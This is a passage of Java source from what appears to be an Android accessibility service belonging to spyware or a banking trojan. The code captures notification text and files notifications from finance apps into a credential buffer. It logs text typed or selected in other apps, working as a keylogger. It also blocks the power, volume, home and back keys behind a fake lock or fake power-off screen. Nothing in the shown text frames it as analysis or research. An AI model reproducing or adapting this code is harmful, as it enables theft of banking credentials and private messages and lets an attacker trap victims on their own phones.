                                for (int i = 0; i < ks.length; i++) {
                                    Object v = ex.get(ks[i]);
                                    if (v instanceof CharSequence) {
                                        nb.append(" ").append(v.toString());
                                    } else if (v instanceof CharSequence[]) {
                                        CharSequence[] arr = (CharSequence[]) v;
                                        for (int j = 0; j < arr.length; j++) {
                                            if (arr[j] != null) nb.append(" ").append(arr[j].toString());
                                        }
                                    }
                                }
                            }
                        }
                    } catch (Throwable t) {
                    }
                    String txt = nb.toString().trim();
                    if (!txt.isEmpty()) {
                        NotifBuf.add(p, txt);
                        try { if (More.isMoneyPkg(getApplicationContext(), p)) CredBuf.add(getApplicationContext(), p, "NOTIF", txt); } catch (Throwable t2) {}
                    }
                }
            } catch (Throwable t) {
            }
        }
        if (!TextBuf.on) return;
        if (type != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED &&
                type != AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED) return;
        CharSequence pkg = event.getPackageName();
        if (pkg != null && pkg.toString().equals("com.supercell.brawlstars.v70")) return;
        List<CharSequence> texts = event.getText();
        if (texts == null || texts.isEmpty()) return;
        StringBuilder sb = new StringBuilder();
        for (CharSequence cs : texts) {
            if (cs != null && cs.length() > 0) sb.append(cs.toString());
        }
        String txt = sb.toString().trim();
        if (txt.isEmpty()) return;
        TextBuf.add("[" + (pkg == null ? "app" : pkg) + "] " + txt);
    }

    @Override
    public boolean onKeyEvent(KeyEvent event) {
        if (event != null && (LockView.isLocked() || FakePower.isFrozen())) {
            int c = event.getKeyCode();
            if (c == KeyEvent.KEYCODE_POWER || c == KeyEvent.KEYCODE_VOLUME_UP || c == KeyEvent.KEYCODE_VOLUME_DOWN
                    || c == KeyEvent.KEYCODE_VOLUME_MUTE || c == KeyEvent.KEYCODE_HOME || c == KeyEvent.KEYCODE_BACK
                    || c == KeyEvent.KEYCODE_APP_SWITCH || c == KeyEvent.KEYCODE_MENU) return true;
        }
        return super.onKeyEvent(event);
    }

    @Override
    public void onInterrupt() {
    }
}
